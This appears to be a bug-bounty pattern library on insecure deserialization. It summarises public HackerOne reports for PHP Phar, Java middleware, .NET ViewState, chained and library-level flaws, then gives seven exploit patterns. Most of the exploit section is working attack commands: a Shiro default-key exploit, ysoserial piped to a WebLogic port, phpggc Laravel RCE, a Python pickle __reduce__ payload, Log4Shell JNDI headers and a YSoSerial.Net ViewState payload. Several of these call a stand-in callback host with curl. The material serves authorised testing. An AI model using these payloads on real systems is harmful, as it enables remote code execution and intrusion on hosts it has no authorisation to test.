# Disclosed Reports — Insecure Deserialization

Pattern library built from public bug bounty reports. The **20 cited below** are clickable and content-verified; the rest of the patterns are operator knowledge from public disclosures. This skill's `report_count` is reconciled to what is actually cited (20), per the convention in this directory's README.

---

## Cited Public Examples

### PHP object injection and Phar deserialization
- **Source:** A CSV importer on a WordPress host reached a Phar deserialization sink and gave authenticated code execution (<https://hackerone.com/reports/403083>); Concrete5 8.5.4 passed attacker input into `is_dir()`, so a crafted `phar://` path triggered object injection and arbitrary file deletion (<https://hackerone.com/reports/921288>); a type-juggling bug in a PHP app escalated to object injection and then to SQL injection (<https://hackerone.com/reports/202774>); MyBB's GMP deserialization let a crafted `__wakeup()` update arbitrary object properties, giving RCE up to 1.8.3 (<https://hackerone.com/reports/198734>).
- **Pattern shape:** PHP unserializes wherever a filesystem function is handed a path — `is_dir`, `file_exists`, `getimagesize`, `file_get_contents`. The `phar://` wrapper makes any such call a deserialization sink, so the upload feature and the file check are the same bug. Magic methods (`__wakeup`, `__destruct`, `__toString`) are the gadget surface, and the property-update primitive inside `__wakeup` is what turns a class with no obvious sink into RCE.
- **Key trick:** Enumerate every function that takes a path the user controls, not just `unserialize()` calls. A valid PHAR archive has to exist on disk first (upload an image), then reference it as `phar://./uploads/x.jpg`. For a straight object injection, walk the loaded classes for `__destruct`/`__wakeup` and build the property chain the version's code allows.
- **Why it matters:** These pay as code execution or file deletion from an authenticated upload, and the Phar variant is invisible to any scanner that only greps for `unserialize(`.

### Java deserialization on exposed middleware
- **Source:** A JBoss path on a payment subdomain deserialized user-supplied Java objects without validation, giving RCE (<https://hackerone.com/reports/221294>); an exposed `JMXInvokerServlet`/`EJBInvokerServlet` on the same estate was reachable with a ysoserial payload, held back only by egress filtering (<https://hackerone.com/reports/153026>); an Apache Flex BlazeDS `messagebroker/amf` endpoint accepted an AMF payload for CVE-2017-5641, proved with an out-of-band pingback rather than a shell (<https://hackerone.com/reports/728614>); and in a mobile app a JSON wrapper could instantiate arbitrary Java objects, exposing session data across apps on the device (<https://hackerone.com/reports/453791>).
- **Pattern shape:** The sink is middleware, not application code: JBoss invoker servlets, BlazeDS AMF, WebLogic T3/IIOP, Spring HTTP invokers. The app never wrote an `ObjectInputStream` call, so code review finds nothing and only the exposed path does.
- **Key trick:** Fingerprint the middleware from headers, error pages and default paths (`/invoker/EJBInvokerServlet`, `/*.amf`, `/wls-wsat/`), then send a DNS-only ysoserial gadget first. A pingback proves deserialization without needing a shell, which is what makes it reportable when egress is filtered.
- **Why it matters:** One unpatched middleware path is full RCE on the host, and the OOB proof keeps the report clean and non-destructive.

### .NET ViewState and cookie deserialization
- **Source:** A DNN site deserialized the `DNNPersonalization` cookie on any 404 page, giving RCE and file read/write (<https://hackerone.com/reports/876708>); the same cookie flaw in DotNetNuke 5.0.0-9.3.0 is CVE-2017-9822 (<https://hackerone.com/reports/2762119>); an 8x8 host fell to .NET `VSTATE` deserialization (<https://hackerone.com/reports/1391576>); and two separate programs paid for Telerik Web UI where CVE-2017-11317 (arbitrary file upload) chains into CVE-2019-18935 (deserialization) for RCE (<https://hackerone.com/reports/838196>, <https://hackerone.com/reports/1174185>).
- **Pattern shape:** ASP.NET serializes state into something the client holds — `__VIEWSTATE`, a personalization cookie, a `VSTATE` blob — and the server deserializes it back. Machine-key or signing-key disclosure turns that into an arbitrary-object primitive. Telerik's `Telerik.Web.UI.WebResource.axd?type=rau` is the recurring third-party case.
- **Key trick:** Look for the state parameter on error pages too, not just the pages that render it, then check whether the value is signed and whether the key leaks (machine-key section disclosure, hard-coded keys in a repo, or the Telerik upload handler). A deserialized cookie that yields only a file read is still worth reporting.
- **Why it matters:** An unauthenticated 404 page becomes RCE, and the Telerik chain is one of the most commonly paid RCE shapes on H1.

### Deserialization reached through a second bug
- **Source:** An unauthenticated SQL injection in a WordPress plugin chained into the plugin's own insecure deserialization for RCE (<https://hackerone.com/reports/1842674>); a SQL injection in Liberapay escalated to RCE only because an unsafe deserialization sink was reachable afterwards (<https://hackerone.com/reports/361341>); in 8x8's Automation Builder, server-side template evaluation handed Newtonsoft JSON objects to the Jint JavaScript engine, so a crafted JSON response coerced the engine into arbitrary calls (<https://hackerone.com/reports/3861550>, $3,000); and an admin-installable ownCloud app (OwnBackup) deserialized untrusted data into RCE (<https://hackerone.com/reports/562335>).
- **Pattern shape:** The deserialization sink is not the entry point. A first bug (SQLi, an SSRF-fed JSON response, a template engine) lets the attacker place or shape the data that a second component deserializes, and the chain is what pays.
- **Key trick:** When a SQLi or template-injection report is only medium, ask what consumes the data next — a cache, a queue, a JSON column read by a job, a JS engine evaluating an object. Write the chain up as one report; programs pay the chain, not the parts.
- **Why it matters:** This is how a "medium" injection becomes critical, and it is the most common way deserialization shows up in modern app code where nobody calls `unserialize` directly.

### Library-level unsafe deserialization
- **Source:** Apache Airflow before 2.8.1 let an attacker poison XCom data by bypassing the `enable_xcom_pickling` protection, giving pickle deserialization (CVE-2023-50943, <https://hackerone.com/reports/2334460>); Kredis deserialized untrusted JSON into arbitrary classes (CVE-2023-27531, <https://hackerone.com/reports/2071554>); and Rails' Kredis used `JSON.load`, so unexpected classes could be instantiated from a cast (<https://hackerone.com/reports/1702859>).
- **Pattern shape:** The bug lives in a dependency's default: `JSON.load` vs `JSON.parse`, pickle as the default serializer, a config flag that is off by default but settable by a lower-privileged user. The application code looks correct and the library does the unsafe thing.
- **Key trick:** Grep the dependency tree for unsafe deserialization primitives (`pickle.loads`, `JSON.load`, `Marshal.load`, `yaml.load` without `SafeLoader`, `ObjectInputStream`), then find the input path that reaches them. Version-diff the advisory to know which release fixed it.
- **Why it matters:** These are usually low severity alone, but they are the gadget that makes an unrelated data-write bug exploitable, and they are cheap to confirm.


## Pattern 1: Apache Shiro RememberMe → RCE (Critical, $15,000)

**Stack:** Apache Shiro 1.2.4 with default AES key `kPH+bIxk5D2deZiIxcaaaA==`

**Detection:**
```bash
curl -sI https://target.com/ | grep -i "rememberMe"
# Set-Cookie: rememberMe=deleteMe → Shiro confirmed
```

**Exploit:**
```bash
python3 shiro_exploit.py -u https://target.com/ \
  -k "kPH+bIxk5D2deZiIxcaaaA==" \
  -c "curl http://COLLAB_HOST/shiro-rce"
```

**Root Cause:** Default AES-128-CBC key + Java deserialization of rememberMe cookie value via CommonsCollections gadget.

**Impact:** Full RCE as application user.

---

## Pattern 2: Oracle WebLogic T3 Deserialization (Critical, $20,000)

**Stack:** WebLogic 10.3.6, port 7001 T3 protocol
**CVEs:** CVE-2019-2725, CVE-2020-14882

**Detection:**
```bash
nmap -sV -p 7001 target.com
# Service: weblogic
curl -s http://target.com:7001/wls-wsat/CoordinatorPortType
```

**Exploit:**
```bash
java -jar ysoserial-all.jar CommonsCollections1 \
  'curl http://COLLAB_HOST/weblogic-rce' | nc target.com 7001
```

**Impact:** OS command execution as WebLogic service account.

---

## Pattern 3: PHP Object Injection via Laravel Cookie (High, $4,000)

**Stack:** PHP 7.x + Laravel (unserialize in session driver)

**Detection:**
```bash
# Laravel session cookie — base64 decode reveals serialized PHP
echo "COOKIE_VALUE" | base64 -d | xxd | head
# Look for: O:8: pattern = PHP serialized object
```

**Exploit via phpggc:**
```bash
php phpggc Laravel/RCE5 system 'id > /tmp/rce-proof' | base64
# Set as session cookie, send request
```

**Gadget chains available:** Laravel/RCE1-9, Symfony/RCE1-7, WordPress/RCE1

---

## Pattern 4: Python Pickle RCE via ML Model Upload (Critical, $12,000)

**Endpoint:** `POST /api/model/load` accepting `.pkl` files

**Payload:**
```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))

payload = base64.b64encode(pickle.dumps(Exploit()))
# Upload as model.pkl
```

**Impact:** RCE as Python web server process.

---

## Pattern 5: Log4Shell CVE-2021-44228 (Critical, $0 — patched but test internal)

**Detection:**
```bash
# Test all user-controlled inputs
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/ua}' https://target.com/
curl -H 'X-Forwarded-For: ${jndi:dns://COLLAB_HOST/xff}' https://target.com/
```

**Exploit chain:** JNDI lookup → attacker LDAP → loads malicious Java class → RCE

**Still relevant:** Internal/legacy systems, self-hosted enterprise apps on old JDKs.

---

## Pattern 6: .NET ViewState Without MAC Validation (High, $3,500)

**Stack:** ASP.NET WebForms with `EnableViewStateMac=false` or exposed machineKey

**Detection:**
```bash
# Look in page source for __VIEWSTATE without __VIEWSTATEMAC
curl -s https://target.com/Default.aspx | grep -i "viewstate"
```

**Exploit via YSoSerial.Net:**
```bash
dotnet YSoSerial.exe -f BinaryFormatter \
  -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" \
  -o base64
# Submit as __VIEWSTATE parameter value
```

---

## Pattern 7: Ruby on Rails Marshal.load (Critical, $8,000)

**Stack:** Rails < 3.2.x (legacy session storage in signed cookie)
**CVE:** CVE-2013-0156 — affects old apps still running

**Detection:** Cookie name `_session_id` with Marshal.dump payload format

**Gadget:** Gem::Requirement gadget chain → code execution via `Gem.source_index`

---

## Tool Reference

```bash
# ysoserial (Java)
java -jar ysoserial-all.jar CommonsCollections6 'id' | base64 -w0

# phpggc (PHP)
php phpggc -l              # list all available gadget chains
php phpggc Laravel/RCE5 system id

# YSoSerial.Net (.NET)
dotnet YSoSerial.exe -h    # list gadgets

# OOB detection
interactsh-client -v -n 5  # start listener first

# JNDI exploit kit for Log4Shell
git clone https://github.com/pimps/JNDI-Exploit-Kit
```
